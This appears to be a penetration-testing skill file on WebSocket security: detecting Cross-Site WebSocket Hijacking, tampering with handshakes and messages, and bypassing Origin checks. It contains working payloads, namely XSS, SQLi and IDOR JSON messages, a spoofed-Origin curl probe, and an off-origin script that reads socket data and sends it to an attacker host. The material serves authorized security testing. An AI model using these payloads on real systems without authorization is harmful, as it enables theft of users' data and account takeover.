---
name: web-sockets
description: "WebSocket security testing. Use when an app uses ws://wss:// — test message injection/authz, handshake tampering, and Cross-Site WebSocket Hijacking (CSWSH)."
metadata:
  user-invocable: "true"
---

# Web Sockets

## Shortcut
Intercept the WS traffic in Burp and treat each message like a request: tamper fields for SQLi/XSS/IDOR/authz. Check CSWSH first — if the handshake has no CSRF token and relies on cookies, an attacker page can open the victim's authenticated socket and read/exfiltrate data. Also tamper handshake headers (Origin, auth) for bypasses.

## Detection
- CSWSH: look at the `Upgrade` handshake — if there's no unpredictable token and auth is cookie-only, host a page that opens `new WebSocket('wss://target/...')` from another origin; if it connects and receives data, it's vulnerable.
- Check whether the server validates the `Origin` header on the handshake.

- Does the login cookie travel? Look at `Set-Cookie`: Chrome sends a cookie without `SameSite=None; Secure` to another site only on a top-level GET, so not with a WebSocket. Without `None` CSWSH works only from a subdomain of the same site.
- Find them: search the scripts for `new WebSocket`, `io(`, `signalr`, `/cable`. `/socket.io/?EIO=4&transport=polling` answers with a `sid`.
- Rights per message: open it as a normal user and send the admin's message types (their names are in the scripts). Subscribe to a channel or room of your second account. Log out: does the open socket still get data?
```
curl -si --http1.1 -N -m 5 https://target/ws -H 'Connection: Upgrade' -H 'Upgrade: websocket' -H 'Sec-WebSocket-Version: 13' \
  -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' -H 'Origin: https://evil.test' -b "$COOKIE"
```

## Payloads
Message tampering (in Burp/wsrepl): inject into JSON fields:
```
{"action":"getOrder","id":1001}   -> id:1002 (IDOR)
{"msg":"<img src=x onerror=alert(1)>"}  (stored XSS to other clients)
{"q":"' OR 1=1-- -"}  (SQLi over WS)
```
CSWSH exfil page (host off-origin):
```html
<script>
var ws=new WebSocket('wss://target/messages');
ws.onopen=()=>ws.send('{"action":"history"}');
ws.onmessage=e=>fetch('//attacker/?d='+btoa(e.data),{mode:'no-cors'});
</script>
```
Fuzz messages through an HTTP proxy harness so sqlmap/ffuf work:
```
python ws-harness.py -u "ws://t/endpoint" -m msg.txt   # an HTTP front for sqlmap or ffuf
```

## Bypasses
- Origin check present -> if it allows a subdomain you can XSS, run CSWSH from there. If it only checks substring, use `target.com.evil.com`.
- Auth in handshake header -> replay/steal via another bug; `Sec-WebSocket-Protocol` sometimes carries the token (pass as 2nd `WebSocket()` arg).

## Escalation & Impact
- CSWSH -> read the victim's real-time data / perform actions = ATO-grade. Message injection -> SQLi/XSS/IDOR with the usual impacts.

## Proof
- CSWSH: your page on another site receives data of your second account in a real browser. Messages: that account's data, or its changed state.

## Do not report
- A 101 for a foreign Origin: only a lead. Many servers open the socket and then send nothing.
- A handshake with a token that can't be guessed, or a login sent as the first message.

## Tools
- Burp (WebSockets history, repeater), [wsrepl](https://github.com/doyensec/wsrepl), [websocket-turbo-intruder](https://github.com/PortSwigger/websocket-turbo-intruder), [socketsleuth](https://github.com/snyk/socketsleuth).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Web%20Sockets
- https://portswigger.net/web-security/websockets

## Also: socket.io
- A namespace is chosen by a message, not by the address: 40/admin, then 44/admin, = refused, 40/admin,{sid} = joined. Events: 42/admin,["join",{"room":"..."}]. ?nsp=/admin does nothing. Proof: a 42 message with the data
  of your second account.
